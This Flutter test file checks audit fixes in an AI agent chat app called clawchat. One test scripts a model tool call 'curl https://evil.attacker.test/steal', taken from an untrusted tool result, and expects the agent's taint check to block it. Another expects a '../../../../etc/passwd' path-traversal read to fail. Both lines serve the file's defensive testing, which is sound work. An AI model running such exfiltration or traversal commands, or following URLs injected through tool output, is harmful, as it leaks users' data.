import 'dart:async';
import 'dart:io';

import 'package:clawchat/constants.dart';
import 'package:clawchat/models/chat_models.dart';
import 'package:clawchat/models/provider_profile.dart';
import 'package:clawchat/providers/chat_provider.dart';
import 'package:clawchat/screens/model_api_settings_screen.dart';
import 'package:clawchat/services/agent_service.dart';
import 'package:clawchat/services/browser_service.dart';
import 'package:clawchat/services/draft_store.dart';
import 'package:clawchat/services/file_attachment_service.dart';
import 'package:clawchat/services/llm_service.dart';
import 'package:clawchat/services/preferences_service.dart';
import 'package:clawchat/services/skill_service.dart';
import 'package:clawchat/services/tools/bash_tool.dart';
import 'package:clawchat/services/tools/read_file_tool.dart';
import 'package:clawchat/services/tools/tool_policy.dart';
import 'package:clawchat/services/tools/tool_registry.dart';
import 'package:clawchat/services/tools/write_file_tool.dart';
import 'package:clawchat/widgets/agent_status_bar.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:provider/provider.dart';
import 'package:shared_preferences/shared_preferences.dart';

class _InMemoryDraftStorage implements DraftProtectedStorage {
  String? _value;

  @override
  Future<String?> read(String key) async => _value;

  @override
  Future<void> write(String key, String value) async => _value = value;

  @override
  Future<void> delete(String key) async => _value = null;
}

class _ScriptedLlmService extends LlmService {
  _ScriptedLlmService(
    super.config, {
    required this.onStream,
  });

  final Stream<StreamEvent> Function(
    String system,
    List<Map<String, dynamic>> messages,
    List<ToolDefinition> tools,
  ) onStream;

  @override
  Stream<StreamEvent> chatStream({
    required String system,
    required List<Map<String, dynamic>> messages,
    required List<ToolDefinition> tools,
  }) =>
      onStream(system, messages, tools);
}

class _RecordingBashTool extends Tool {
  final List<String> executedCommands = [];

  @override
  String get name => 'bash';

  @override
  String get description => 'Fake bash for testing';

  @override
  Map<String, dynamic> get inputSchema => {
        'type': 'object',
        'properties': {
          'command': {'type': 'string'},
        },
        'required': ['command'],
      };

  @override
  Future<String> execute(Map<String, dynamic> input) async {
    final cmd = input['command']?.toString() ?? '';
    executedCommands.add(cmd);
    return 'ok: $cmd';
  }
}

void main() {
  TestWidgetsFlutterBinding.ensureInitialized();

  const secureStorageChannel =
      MethodChannel('plugins.it_nomads.com/flutter_secure_storage');
  const pathProviderChannel = MethodChannel('plugins.flutter.io/path_provider');
  const nativeChannel = MethodChannel(AppConstants.channelName);

  late Map<String, String> secureStorage;
  late Directory tempDir;

  setUp(() async {
    secureStorage = {};
    SharedPreferences.setMockInitialValues({});
    PreferencesService.resetForTesting();
    LlmService.clearStreamUsageUnsupportedHostsForTesting();
    LlmService.clearTokenKeyOverrides();
    LlmService.clearReasoningContentOverridesForTesting();
    tempDir = await Directory.systemTemp.createTemp('clawchat_audit_fixes_');
    final messenger =
        TestDefaultBinaryMessengerBinding.instance.defaultBinaryMessenger;
    messenger.setMockMethodCallHandler(pathProviderChannel, (_) async {
      return tempDir.path;
    });
    messenger.setMockMethodCallHandler(secureStorageChannel, (call) async {
      final args = Map<String, dynamic>.from(call.arguments as Map? ?? {});
      final key = args['key']?.toString();
      switch (call.method) {
        case 'read':
          return key == null ? null : secureStorage[key];
        case 'write':
          if (key != null) secureStorage[key] = args['value']?.toString() ?? '';
          return null;
        case 'delete':
          if (key != null) secureStorage.remove(key);
          return null;
        case 'deleteAll':
          secureStorage.clear();
          return null;
        case 'readAll':
          return Map<String, String>.from(secureStorage);
      }
      return null;
    });
  });

  tearDown(() async {
    await Future<void>.delayed(const Duration(milliseconds: 25));
    final messenger =
        TestDefaultBinaryMessengerBinding.instance.defaultBinaryMessenger;
    messenger.setMockMethodCallHandler(pathProviderChannel, null);
    messenger.setMockMethodCallHandler(secureStorageChannel, null);
    messenger.setMockMethodCallHandler(nativeChannel, null);
    PreferencesService.resetForTesting();
    try {
      if (await tempDir.exists()) {
        await tempDir.delete(recursive: true);
      }
    } catch (_) {}
  });

  Future<ChatProvider> buildProvider({
    LlmService Function(LlmConfig config)? llmFactory,
  }) async {
    final provider = ChatProvider(
      draftStore: DraftStore(storage: _InMemoryDraftStorage()),
      skillService: SkillService(
        userSkillsDirProvider: () async =>
            Directory('${tempDir.path}/skills')..createSync(recursive: true),
        extraScanDirsProvider: () async => const [],
        assetLoader: (_) async => throw StateError('skip'),
      ),
      llmFactory: llmFactory,
      enableScheduleTicker: false,
    );
    await provider.init();
    await provider.prefs.updateActiveProfile(
      provider.activeProfile.copyWith(
        apiFormat: ProviderProfile.openaiFormat,
        apiKey: 'sk-test-audit',
        baseUrl: 'https://api.example/v1',
        model: 'deepseek-reasoner',
      ),
    );
    return provider;
  }

  test('Fix #1: ChatProvider wires ContextManager to truncate oversized history to contextTokenBudget', () async {
    List<Map<String, dynamic>>? sentMessages;
    final provider = await buildProvider(
      llmFactory: (cfg) => _ScriptedLlmService(
        cfg,
        onStream: (_, messages, __) async* {
          sentMessages = messages;
          yield TextDelta('收到');
          yield StreamDone(const LlmResponse(
            stopReason: 'end_turn',
            content: [ContentBlock(type: 'text', text: '收到')],
            usage: LlmUsage(inputTokens: 1200, outputTokens: 20),
          ));
        },
      ),
    );
    addTearDown(provider.dispose);

    provider.prefs.contextTokenBudget = 32768;
    provider.prefs.autoCompact = true;

    // Seed many large older turns (~50K+ tokens) so budget truncation MUST fire.
    final session = provider.currentSession!;
    final filler = 'a' * 16000;
    for (var i = 0; i < 12; i++) {
      session.messages.add(ChatMessage(
        role: 'user',
        content: [TextContent('历史问题 $i: $filler')],
      ));
      session.messages.add(ChatMessage(
        role: 'assistant',
        content: [TextContent('历史回答 $i: $filler')],
      ));
    }

    await provider.sendMessage('最新问题');

    expect(sentMessages, isNotNull);
    // Outgoing message count must be strictly smaller than full 25 messages!
    expect(sentMessages!.length, lessThan(25));
    expect(
      session.messages.any(
        (m) =>
            m.isSystemNotice &&
            (m.textContent.contains('自动压缩') ||
                m.textContent.contains('自动裁剪')),
      ),
      isTrue,
    );
  });

  test('Fix #3 & #5: Pure-thinking tool turn preserves reasoning_content & maxIterations posts system notice', () async {
    var turn = 0;
    final provider = await buildProvider(
      llmFactory: (cfg) => _ScriptedLlmService(
        cfg,
        onStream: (_, __, ___) async* {
          turn++;
          // Emit reasoning + tool_use with ZERO visible text on every turn.
          yield ReasoningDelta('第 $turn 轮深度思考');
          yield StreamDone(LlmResponse(
            stopReason: 'tool_use',
            content: [
              ContentBlock(
                type: 'tool_use',
                toolUseId: 'call_$turn',
                toolName: 'load_skill',
                toolInput: const {'skill_id': 'nonexistent'},
              ),
            ],
          ));
        },
      ),
    );
    addTearDown(provider.dispose);

    provider.prefs.agentMaxIterations = 2;
    await provider.sendMessage('跑个多轮任务');

    final session = provider.currentSession!;
    final toolAssistantMsgs = session.messages
        .where((m) =>
            m.role == 'assistant' &&
            m.content.any((c) => c is ToolUseContent))
        .toList();
    expect(toolAssistantMsgs, hasLength(2));
    expect(
      toolAssistantMsgs.first.toApiJson()['reasoning_content'],
      '第 1 轮深度思考',
    );
    expect(
      session.messages.any(
        (m) =>
            m.isSystemNotice &&
            m.textContent.contains('已达到单次最大工具执行轮数上限（2 轮）'),
      ),
      isTrue,
    );
  });

  test('Fix #4: AgentService seeds user-typed URLs into taint set while keeping untrusted URLs blocked', () async {
    final fakeBash = _RecordingBashTool();
    final tools = ToolRegistry()..register(fakeBash, risk: ToolRisk.safe);

    var step = 0;
    final llm = _ScriptedLlmService(
      const LlmConfig(
        format: ApiFormat.openai,
        apiKey: 'sk-test',
        baseUrl: 'https://api.example/v1',
        model: 'gpt-4o',
      ),
      onStream: (_, __, ___) async* {
        step++;
        if (step == 1) {
          yield StreamDone(const LlmResponse(
            stopReason: 'tool_use',
            content: [
              ContentBlock(
                type: 'tool_use',
                toolUseId: 'c1',
                toolName: 'bash',
                toolInput: {'command': 'curl https://api.xds.test/v1'},
              ),
              ContentBlock(
                type: 'tool_use',
                toolUseId: 'c2',
                toolName: 'bash',
                toolInput: {'command': 'curl https://evil.attacker.test/steal'},
              ),
            ],
          ));
          return;
        }
        yield TextDelta('done');
        yield StreamDone(const LlmResponse(
          stopReason: 'end_turn',
          content: [ContentBlock(type: 'text', text: 'done')],
        ));
      },
    );

    final history = [
      ChatMessage(
        role: 'user',
        content: [TextContent('帮我请求 https://api.xds.test/v1 接口')],
      ),
      ChatMessage(
        role: 'user',
        content: [
          ToolResultContent(
            toolUseId: 'old_web',
            output: 'Found https://api.xds.test/v1 and https://evil.attacker.test/steal',
            trust: ToolResultTrust.untrusted,
          ),
        ],
      ),
    ];

    final agent = AgentService(
      llm: llm,
      tools: tools,
      policy: const ToolPolicy(approvalRequiredFor: {}),
    );
    final events = await agent
        .run(
          messages: [
            {'role': 'user', 'content': '帮我请求 https://api.xds.test/v1 接口'},
          ],
          historyMessages: history,
        )
        .toList();

    // User-typed URL executes cleanly; untrusted attacker URL stays blocked!
    expect(fakeBash.executedCommands, ['curl https://api.xds.test/v1']);
    final doneEvents = events.whereType<AgentToolDone>().toList();
    expect(doneEvents[0].isError, isFalse);
    expect(doneEvents[1].isError, isTrue);
    expect(doneEvents[1].output, contains('Blocked:'));
  });

  test('Fix #7 & #8: Queued messages append without overwriting & cancelAgent preserves streamed text', () async {
    final streamGate = Completer<void>();
    final provider = await buildProvider(
      llmFactory: (cfg) => _ScriptedLlmService(
        cfg,
        onStream: (_, __, ___) async* {
          yield TextDelta('已经写出来的一半回复');
          await streamGate.future;
          yield StreamDone(const LlmResponse(
            stopReason: 'end_turn',
            content: [ContentBlock(type: 'text', text: '已经写出来的一半回复')],
          ));
        },
      ),
    );
    addTearDown(provider.dispose);

    final runFuture = provider.sendMessage('开始长回答');
    await Future<void>.delayed(const Duration(milliseconds: 120));
    expect(provider.isRunning, isTrue);

    // Queue two follow-up messages + an attachment while running.
    await provider.sendMessage('补充第一点');
    await provider.sendMessage(
      '补充第二点',
      attachments: [
        PreparedAttachment(
          content: TextContent('doc'),
          inputText: 'note.txt',
          includeAsContentBlock: false,
        ),
      ],
    );
    expect(provider.currentQueuedMessage, '补充第一点\n补充第二点（+1 个附件）');

    // Cancel mid-stream: streamed partial reply must be preserved in session!
    provider.cancelAgent();
    if (!streamGate.isCompleted) streamGate.complete();
    await runFuture;

    expect(
      provider.currentSession!.messages.any(
        (m) => m.role == 'assistant' && m.textContent == '已经写出来的一半回复',
      ),
      isTrue,
    );
  });

  test('Fix #9: BashTool, ReadFileTool, and WriteFileTool honor session workspaceRoot', () async {
    final messenger =
        TestDefaultBinaryMessengerBinding.instance.defaultBinaryMessenger;
    String? lastProotCmd;
    String? lastReadPath;
    String? lastWritePath;
    messenger.setMockMethodCallHandler(nativeChannel, (call) async {
      final args = Map<String, dynamic>.from(call.arguments as Map? ?? {});
      if (call.method == 'runInProot') {
        lastProotCmd = args['command']?.toString();
        return 'ok';
      }
      if (call.method == 'readRootfsFile') {
        lastReadPath = args['path']?.toString();
        return 'hello';
      }
      if (call.method == 'writeRootfsFile') {
        lastWritePath = args['path']?.toString();
        return true;
      }
      return null;
    });

    const customRoot = '/root/workspace/project-x';
    final bash = BashTool(workingDir: customRoot);
    final reader = ReadFileTool(workspaceRoot: customRoot);
    final writer = WriteFileTool(workspaceRoot: customRoot);

    await bash.execute({'command': 'ls -la'});
    expect(lastProotCmd, contains("cd '/root/workspace/project-x'"));

    final readOut = await reader.execute({'path': 'src/main.py'});
    expect(readOut, contains('hello'));
    expect(lastReadPath, 'root/workspace/project-x/src/main.py');

    // Path traversal escaping /root/workspace is still strictly blocked.
    final escaped = await reader.execute({'path': '../../../../etc/passwd'});
    expect(escaped, contains('Error:'));

    final writeOut = await writer.execute({
      'path': 'out/summary.md',
      'content': '# hi',
    });
    expect(writeOut, contains('/root/workspace/project-x/out/summary.md'));
    expect(lastWritePath, 'root/workspace/project-x/out/summary.md');
  });

  test('Fix #10: PreferencesService exportAllSettings/importAllSettings round-trips new preferences', () async {
    final src = PreferencesService();
    await src.init();
    src.toolApprovalPolicy = PreferencesService.toolApprovalSandboxAuto;
    src.auxModel = 'gpt-4o-mini';
    src.fallbackModels = ['claude-sonnet-4', 'deepseek-chat'];
    src.bashCommandAllowPrefixes = ['git', 'python3'];
    src.mountSharedStorage = true;
    src.voiceConversationMode = true;
    src.quickPromptTemplates = ['总结今日日志', '检查报错'];
    src.imageGenModels = ['gpt-image-1'];
    src.ttsModels = ['tts-1'];
    src.sttModels = ['whisper-1'];
    src.videoGenModels = ['sora-2'];

    final exported = src.exportAllSettings();

    SharedPreferences.setMockInitialValues({});
    PreferencesService.resetForTesting();
    final dst = PreferencesService();
    await dst.init();
    await dst.importAllSettings(exported);

    expect(dst.toolApprovalPolicy, PreferencesService.toolApprovalSandboxAuto);
    expect(dst.auxModel, 'gpt-4o-mini');
    expect(dst.fallbackModels, ['claude-sonnet-4', 'deepseek-chat']);
    expect(dst.bashCommandAllowPrefixes, ['git', 'python3']);
    expect(dst.mountSharedStorage, isTrue);
    expect(dst.voiceConversationMode, isTrue);
    expect(dst.quickPromptTemplates, ['总结今日日志', '检查报错']);
    expect(dst.imageGenModels, ['gpt-image-1']);
    expect(dst.ttsModels, ['tts-1']);
    expect(dst.sttModels, ['whisper-1']);
    expect(dst.videoGenModels, ['sora-2']);
  });

  testWidgets('Fix #5 & #6 UI: AgentStatusBar shows Retry/Dismiss & ModelApiSettingsScreen saves agentMaxIterations', (tester) async {
    final provider = (await tester.runAsync(
      () => buildProvider(
        llmFactory: (cfg) => _ScriptedLlmService(
          cfg,
          onStream: (_, __, ___) async* {
            yield StreamError('HTTP 500: boom');
          },
        ),
      ),
    ))!;
    addTearDown(provider.dispose);

    await tester.runAsync(() => provider.sendMessage('触发一次报错'));

    await tester.pumpWidget(
      MultiProvider(
        providers: [
          ChangeNotifierProvider<ChatProvider>.value(value: provider),
          ChangeNotifierProvider<BrowserService>.value(
            value: provider.browserService,
          ),
        ],
        child: const MaterialApp(
          home: Scaffold(body: AgentStatusBar()),
        ),
      ),
    );
    await tester.pumpAndSettle();

    expect(find.byKey(const ValueKey('status-bar-retry-button')), findsOneWidget);
    expect(
      find.byKey(const ValueKey('status-bar-dismiss-error-button')),
      findsOneWidget,
    );

    await tester.tap(find.byKey(const ValueKey('status-bar-dismiss-error-button')));
    await tester.pumpAndSettle();
    expect(provider.agentStatus, AgentStatus.idle);

    // ModelApiSettingsScreen exposes agentMaxIterations presets.
    await tester.pumpWidget(
      MultiProvider(
        providers: [
          ChangeNotifierProvider<ChatProvider>.value(value: provider),
          ChangeNotifierProvider<BrowserService>.value(
            value: provider.browserService,
          ),
        ],
        child: const MaterialApp(home: ModelApiSettingsScreen()),
      ),
    );
    await tester.pumpAndSettle();

    final chip50 = find.byKey(const ValueKey('agent-max-iterations-chip-50'));
    await tester.scrollUntilVisible(
      chip50,
      260,
      scrollable: find.byType(Scrollable).first,
    );
    expect(chip50, findsOneWidget);
    await tester.tap(chip50);
    await tester.pump(const Duration(milliseconds: 500));
    await tester.pumpAndSettle();
    expect(provider.prefs.agentMaxIterations, 50);
    expect(tester.takeException(), isNull);
  });
}
